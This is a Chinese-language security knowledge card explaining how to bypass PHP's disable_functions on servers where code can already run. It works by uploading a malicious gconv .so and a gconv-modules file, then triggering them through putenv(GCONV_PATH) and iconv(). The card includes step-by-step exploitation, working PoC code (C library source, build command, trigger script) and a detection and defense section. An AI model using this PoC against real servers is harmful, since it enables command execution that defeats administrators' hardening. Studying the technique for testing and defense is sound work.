---
id: web-php-rce-iconv-gconv-path-disable-functions-bypass
title: PHP disable_functions 绕过：任意文件上传把 gconv-modules 与恶意 .so 放进可写目录，putenv 设 GCONV_PATH 后调用 iconv 触发 gconv_init 执行
type: scenario
domain: web
path: web/php/rce
technique: php-iconv-gconv-path-disable-functions-bypass
aliases:
- PHP iconv 绕过禁用函数
- GCONV_PATH 任意命令执行
- gconv-modules 恶意 so
- disable_functions bypass iconv
- glibc iconv 加载恶意 so
tags:
- php
- rce
- disable-functions
- bypass
- iconv
- gconv
- glibc
- file-upload
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V844
  verified_at: '2026-11-16T05:01:06+08:00'
  notes: 已对照原文核对：文章末尾明确给出 putenv("GCONV_PATH=/tmp/")+iconv("自定义字符集名","UTF-8","whatever") 思路与『上传 so/gconv-modules 到 /tmp』前提，卡片与其一致；原文仅引用外链博客、无复现截图，confidence medium 合适。未给版本区间，versions 留空；与 LD_PRELOAD/FastCGI extension 绕过卡为不同底层路径
---

## 一句话结论

PHP 的 `iconv()` 最终调用 glibc 的 `iconv_open()`，而 glibc 按 `GCONV_PATH` 指定的目录读取 `gconv-modules` 并加载其中的字符集转换 `.so`，模块加载时自动执行 `gconv_init()`；因此在已 getshell 但 `disable_functions` 禁掉 `system/exec` 等函数的场景，只要还有任意文件上传能写 `/tmp`、且 `putenv`/`iconv` 未被禁用，就能上传 `gconv-modules` 与恶意 `.so`，用 `putenv("GCONV_PATH=/tmp/"); iconv("自定义字符集", "UTF-8", "x");` 在 .so 的 C 代码里执行命令，绕过 PHP 层的函数禁用。

## 原理

- `disable_functions` 只在 PHP 层拦截被列出的函数调用；`iconv`、`putenv` 通常不在禁用列表（或业务需要保留），它们进入的是 glibc 的字符集转换实现。
- glibc 的 `iconv_open` 需要知道字符集转换模块的位置：`GCONV_PATH` 环境变量可覆盖默认的 gconv 模块目录。`iconv_open` 读取该目录下的 `gconv-modules` 配置文件，按 `module <源字符集>// <目标字符集>// <模块名> <cost>` 的格式加载对应共享库，并在 `dlopen` 后调用库中的 `gconv_init()`（加载阶段即执行，不需要真正完成转换）。
- 攻击者因此准备三样东西：`gconv-modules`（声明 `UTF-8//` 到自定义字符集 `PWNKIT//` 使用模块 `pwnkit`）、编译好的 `pwnkit.so`（实现空的 `gconv()` 与执行命令的 `gconv_init()`）、以及可控的 `GCONV_PATH`（指向两者所在目录）。上传一个内容为 `<?php putenv("GCONV_PATH=/tmp/"); iconv("PWNKIT","UTF-8","whatever"); ?>` 的脚本后访问，即触发 `.so` 加载执行。
- `.so` 中的命令执行是 C 库调用，不受 PHP `disable_functions` 约束；执行身份为 PHP-FPM/Apache 进程用户（通常是 www-data），用于反弹 shell、写文件等后利用。
- 该机制与 CVE-2021-4034（PwnKit）共用 gconv 加载链，区别是不需要 SUID 程序：攻击者已经能在 PHP 进程里设置环境变量并调用 iconv，直接控制转换流程。

## 触发条件

- 攻击者已能在目标上执行 PHP 代码（如一句话/webshell），但 `disable_functions` 禁用了命令执行类函数。
- `putenv` 与 `iconv` 未被禁用；PHP 启用了 iconv 扩展（常见默认开启）。
- 存在任意文件上传或任意文件写，能把 `gconv-modules` 与架构匹配的恶意 `.so` 写到已知可写目录（如 `/tmp`）；文章场景为配合任意文件上传漏洞。
- 目录可被 PHP 进程读取，`.so` 依赖的 glibc 版本与目标兼容。

## 利用步骤

1. 确认 `disable_functions` 列表与可用函数：`phpinfo()`/`ini_get('disable_functions')`，确认 `iconv`、`putenv` 不在其中。
2. 编写恶意模块源码（`gconv()` 为空，`gconv_init()` 内执行命令或反弹 shell），按目标架构编译：`gcc pwnkit.c -o pwnkit.so -shared -fPIC`。
3. 准备 `/tmp/gconv-modules`：`module UTF-8// PWNKIT// pwnkit 1`。
4. 通过任意文件上传把 `gconv-modules` 与 `pwnkit.so` 写入 `/tmp`（或其它已知可写且可读目录）。
5. 执行 `putenv("GCONV_PATH=/tmp/"); iconv("PWNKIT","UTF-8","whatever");`，`gconv_init()` 被调用，命令在 .so 内执行。
6. 若无命令回显，改为反弹 shell 或把结果写到 Web 可读文件。

## PoC

恶意 .so 源码：

```c
#include <stdlib.h>
#include <unistd.h>
void gconv() {}
void gconv_init() {
    system("/bin/bash -c 'id > /tmp/out.txt'");
    exit(0);
}
```

编译与文件：

```bash
gcc pwnkit.c -o pwnkit.so -shared -fPIC
# gconv-modules 内容
module UTF-8// PWNKIT// pwnkit 1
```

触发脚本（上传到 Web 目录后访问）：

```php
<?php
    putenv("GCONV_PATH=/tmp/");
    iconv("PWNKIT", "UTF-8", "whatever");
?>
```

```text
# 需先通过上传点把 gconv-modules 与 pwnkit.so 落到 /tmp
```

## 变体与关联

- 同类 disable_functions 绕过：LD_PRELOAD 劫持（[[web-php-rce-disable-functions-ld-preload]]、[[web-php-rce-disable-functions-ldpreload-antsword-proxy]]），原理同为“PHP 层函数被禁但底层动态加载仍可控”；本卡走 glibc iconv/gconv 路径，不依赖 putenv 加载 LD_PRELOAD 是否被过滤。
- 触发方式变体：`iconv` 也可换成 `mb_convert_encoding` 等最终进入 glibc iconv 的函数（取决于扩展实现）；`GCONV_PATH` 也可指向上传目录的任意路径。
- 与 CVE-2021-4034 的 gconv 加载链同源，见 [[pentest-privilege-escalation-pkexec-pwnkit-gconv-injection]]；区别是本卡不需要 SUID/本地提权，只需 PHP 进程内的环境变量控制。
- 边界：`putenv` 被禁用、`iconv` 扩展未安装、上传目录不可执行 `dlopen`（如 noexec 且库加载受限）、或目标 glibc 与 .so 不兼容时失效；部分加固环境在 FPM 池禁用 `putenv`。

## 检测与防御

- 检测：Web 可写目录（尤其 /tmp）出现 `gconv-modules` 与无来源的 `.so`；PHP 进程调用 `putenv` 设置 `GCONV_PATH` 后紧跟 `iconv` 调用；`iconv` 使用异常字符集名（非标准字符集）且伴随新进程/反弹连接。
- 防御：`disable_functions` 同时覆盖 `putenv`、`iconv` 等未直接执行但可被滥用的函数（评估业务影响）；上传目录不可执行且与临时目录隔离；open_basedir 限制可写目录；监控 Web 目录动态库文件；及时清理 webshell 与上传功能漏洞。
